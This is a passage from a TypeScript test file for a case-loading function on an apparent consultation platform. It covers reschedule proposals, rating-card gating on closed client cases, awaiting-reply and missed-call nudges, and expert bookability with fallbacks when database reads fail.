    expect(view.rescheduleProposals[0]?.actorLabel).toBe('Amara');
    expect(m.findNames).toHaveBeenCalledTimes(1);
  });

  it('is EMPTY in the common case — no live proposal anywhere', async () => {
    const view = await loadOrThrow();
    expect(view.rescheduleProposals).toEqual([]);
  });

  it('carries the MEETING’s booked length, not a fabricated per-option one', async () => {
    seed({ access: { lens: 'client' } });
    m.listMeetings.mockResolvedValue([
      meeting('m-next', {
        status: 'scheduled',
        outcome: null,
        startedAt: null,
        scheduledStart: NEXT_START,
        scheduledEnd: new Date('2026-08-20T10:30:00Z'),
      }),
    ]);
    m.findLiveProposals.mockResolvedValue([proposalSummary('m-next', 'proposal-next', NEXT_START)]);
    m.findProposalForAnswer.mockResolvedValue(proposalDetail('proposal-next'));

    const view = await loadOrThrow();

    expect(view.rescheduleProposals[0]?.durationMinutes).toBe(30);
  });
});

/**
 * THE IN-APP RATING CARD. `readRatingCard` is called ONLY on a CLOSED CLIENT-lens case,
 * and with `requireHeldConsultation: true` for BOTH `resolved` AND `auto_inactive` — the
 * case-surface close is gated only on `isOpen`, not on any consultation count, so the
 * never-consulted gate applies to EVERY closed case.
 */
describe('loadCase — the in-app rating card', () => {
  it('never calls readRatingCard on an OPEN client case', async () => {
    const view = await loadOrThrow();

    expect(mockReadRatingCard).not.toHaveBeenCalled();
    expect(view.lens).toBe('client');
    if (view.lens === 'client') {
      expect(view.rating).toBeNull();
    }
  });

  it('calls readRatingCard with requireHeldConsultation: true on a manually RESOLVED case', async () => {
    seed({ caseRow: { closedAt: new Date('2026-08-01T00:00:00Z'), closeReason: 'resolved' } });

    await loadOrThrow();

    expect(mockReadRatingCard).toHaveBeenCalledWith({
      engagementId: ENGAGEMENT_ID,
      viewerUserId: USER_ID,
      requireHeldConsultation: true,
      now: NOW,
    });
  });

  it('calls readRatingCard with requireHeldConsultation: true on an AUTO_INACTIVE case too', async () => {
    seed({ caseRow: { closedAt: new Date('2026-08-01T00:00:00Z'), closeReason: 'auto_inactive' } });

    await loadOrThrow();

    expect(mockReadRatingCard).toHaveBeenCalledWith({
      engagementId: ENGAGEMENT_ID,
      viewerUserId: USER_ID,
      requireHeldConsultation: true,
      now: NOW,
    });
  });

  it('passes a null read through as `rating: null`', async () => {
    seed({ caseRow: { closedAt: new Date('2026-08-01T00:00:00Z'), closeReason: 'resolved' } });
    mockReadRatingCard.mockResolvedValue(null);

    const view = await loadOrThrow();

    expect(view.lens).toBe('client');
    if (view.lens === 'client') {
      expect(view.rating).toBeNull();
    }
  });

  it('passes a non-null read through onto the client arm', async () => {
    seed({ caseRow: { closedAt: new Date('2026-08-01T00:00:00Z'), closeReason: 'resolved' } });
    const RATING_VIEW = {
      engagementId: ENGAGEMENT_ID,
      state: { kind: 'none' as const },
      existingBody: null,
      capture: buildReviewCaptureSeeds(),
    };
    mockReadRatingCard.mockResolvedValue(RATING_VIEW);

    const view = await loadOrThrow();

    expect(view.lens).toBe('client');
    if (view.lens === 'client') {
      expect(view.rating).toEqual(RATING_VIEW);
    }
  });

  it('never calls readRatingCard on the EXPERT lens, which has no `rating` key at all', async () => {
    seed({
      access: { lens: 'expert' },
      caseRow: { closedAt: new Date('2026-08-01T00:00:00Z'), closeReason: 'resolved' },
    });

    const view = await loadOrThrow();

    expect(mockReadRatingCard).not.toHaveBeenCalled();
    expect(view.lens).toBe('expert');
    expect('rating' in view).toBe(false);
  });
});

/**
 * BAL-705 — the case surface before any call: the awaiting-reply nudge pair, `expertBookable`,
 * and the rule that a closed case reads no awaiting state at all.
 */
describe('loadCase — message-first case (BAL-705)', () => {
  const AWAITING_ROW = {
    engagementId: ENGAGEMENT_ID,
    caseTitle: 'Flow interview loop',
    companyId: 'company-1',
    companyName: 'Northwind Industrial',
    companyIsPersonal: false,
    expertProfileId: PROFILE_ID,
    firstClientMessageAt: new Date('2026-08-19T09:00:00Z'),
    clientSenderFirstName: 'Jordan',
    clientSenderLastName: 'Lee',
  };

  it('shows the client awaiting_reply while the expert has not answered', async () => {
    m.findAwaitingExpertReply.mockResolvedValue(AWAITING_ROW);
    const view = await loadOrThrow();
    expect(view.nudge).toEqual({ kind: 'awaiting_reply' });
    expect(m.findAwaitingExpertReply).toHaveBeenCalledWith(ENGAGEMENT_ID);
  });

  it('shows the expert reply_needed, labelled "{sender} @ {company}"', async () => {
    seed({ access: { lens: 'expert' } });
    m.findAwaitingExpertReply.mockResolvedValue(AWAITING_ROW);
    const view = await loadOrThrow();
    expect(view.nudge).toEqual({
      kind: 'reply_needed',
      clientLabel: 'Jordan Lee @ Northwind Industrial',
    });
  });

  it('labels a personal-workspace sender by name alone', async () => {
    seed({ access: { lens: 'expert' } });
    m.findAwaitingExpertReply.mockResolvedValue({
      ...AWAITING_ROW,
      companyName: 'Jordan Lee',
      companyIsPersonal: true,
    });
    const view = await loadOrThrow();
    expect(view.nudge).toEqual({ kind: 'reply_needed', clientLabel: 'Jordan Lee' });
  });

  it('falls back to "A client" when the sender has no name', async () => {
    seed({ access: { lens: 'expert' } });
    m.findAwaitingExpertReply.mockResolvedValue({
      ...AWAITING_ROW,
      clientSenderFirstName: null,
      clientSenderLastName: null,
    });
    const view = await loadOrThrow();
    expect(view.nudge).toEqual({
      kind: 'reply_needed',
      clientLabel: 'A client @ Northwind Industrial',
    });
  });

  describe('the expert missed_call nudge (BAL-707)', () => {
    const MISSED_ROW = {
      engagementId: ENGAGEMENT_ID,
      ringId: 'ring-1',
      attemptId: null,
      ringCreatedAt: new Date('2026-08-19T09:00:00Z'),
      callerUserId: 'caller-1',
      callerFirstName: 'Jordan',
      callerLastName: 'Lee',
      companyName: 'Northwind Industrial',
      companyIsPersonal: false,
    };

    it('shows missed_call on the expert lens, outranking reply_needed', async () => {
      seed({ access: { lens: 'expert' } });
      m.findOpenMissedCall.mockResolvedValue(MISSED_ROW);
      m.findAwaitingExpertReply.mockResolvedValue(AWAITING_ROW);
      m.findBookable.mockResolvedValue(true);
      const view = await loadOrThrow();
      expect(view.nudge).toEqual({
        kind: 'missed_call',
        clientLabel: 'Jordan Lee @ Northwind Industrial',
        companyLabel: 'Northwind Industrial',
        expertBookable: true,
      });
      expect(m.findOpenMissedCall).toHaveBeenCalledWith(ENGAGEMENT_ID);
      expect(m.findBookable).toHaveBeenCalledWith(PROFILE_ID);
    });

    it('names a personal workspace by the caller alone', async () => {
      seed({ access: { lens: 'expert' } });
      m.findOpenMissedCall.mockResolvedValue({
        ...MISSED_ROW,
        companyName: 'Jordan Lee',
        companyIsPersonal: true,
      });
      const view = await loadOrThrow();
      expect(view.nudge).toEqual({
        kind: 'missed_call',
        clientLabel: 'Jordan Lee',
        companyLabel: 'Jordan Lee',
        expertBookable: true,
      });
    });

    it('a failed bookable read is not bookable', async () => {
      seed({ access: { lens: 'expert' } });
      m.findOpenMissedCall.mockResolvedValue(MISSED_ROW);
      m.findBookable.mockRejectedValue(new Error('db down'));
      const view = await loadOrThrow();
      expect(view.nudge).toMatchObject({ kind: 'missed_call', expertBookable: false });
    });

    it('a failed missed-call read falls back to the base nudge and does not fail the page', async () => {
      seed({ access: { lens: 'expert' } });
      m.findOpenMissedCall.mockRejectedValue(new Error('db down'));
      const view = await loadOrThrow();
      expect(view.nudge).toEqual({ kind: 'nothing_booked' });
    });

    it('is never read on the client lens or a closed case', async () => {
      m.findOpenMissedCall.mockResolvedValue(MISSED_ROW);
      await loadOrThrow();
      seed({
        access: { lens: 'expert' },
        caseRow: { closedAt: new Date('2026-08-01T00:00:00Z'), closeReason: 'resolved' },
      });
      await loadOrThrow();
      expect(m.findOpenMissedCall).not.toHaveBeenCalled();
    });
  });

  it('reads no awaiting state for a CLOSED case', async () => {
    seed({ caseRow: { closedAt: new Date('2026-08-01T00:00:00Z'), closeReason: 'resolved' } });
    m.findAwaitingExpertReply.mockResolvedValue(AWAITING_ROW);
    const view = await loadOrThrow();
    expect(m.findAwaitingExpertReply).not.toHaveBeenCalled();
    expect(view.nudge).toBeNull();
  });

  it('exposes expertBookable on the client lens', async () => {
    m.findBookable.mockResolvedValue(false);
    const view = await loadOrThrow();
    expect(view.expertBookable).toBe(false);
    expect(m.findBookable).toHaveBeenCalledWith(PROFILE_ID);
  });

  it('suppresses the nothing_booked nudge for a client whose expert cannot be booked', async () => {
    m.findBookable.mockResolvedValue(false);
    const view = await loadOrThrow();
    expect(view.nudge).toBeNull();
  });

  it('is false on the expert lens and never reads bookability', async () => {
    seed({ access: { lens: 'expert' } });
    const view = await loadOrThrow();
    expect(view.expertBookable).toBe(false);
    expect(m.findBookable).not.toHaveBeenCalled();
  });

  it('degrades a failed bookable read to false with a warning, and still renders', async () => {
    m.findBookable.mockRejectedValue(new Error('db down'));
    const view = await loadOrThrow();
    expect(view.expertBookable).toBe(false);
    expect(log.warn).toHaveBeenCalledWith(
      'Case surface bookable read failed',
      expect.objectContaining({ expertProfileId: PROFILE_ID })
    );
  });
});
